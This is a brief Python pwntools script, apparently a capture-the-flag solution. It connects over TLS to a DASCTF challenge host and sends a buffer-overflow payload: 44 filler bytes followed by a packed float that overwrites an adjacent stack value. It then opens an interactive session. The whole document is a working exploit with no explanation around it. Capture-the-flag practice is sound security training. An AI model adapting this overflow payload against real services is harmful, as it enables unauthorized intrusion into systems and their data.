from pwn import*
import struct
p=remote("a72580b8ce33379c64edfade.tcp-ctf2.dasctf.com", 9999, ssl=True, sni="a72580b8ce33379c64edfade.tcp-ctf2.dasctf.com")
payload=b'A'*44+struct.pack("<f",11.28125)
p.sendline(payload)
p.interactive()

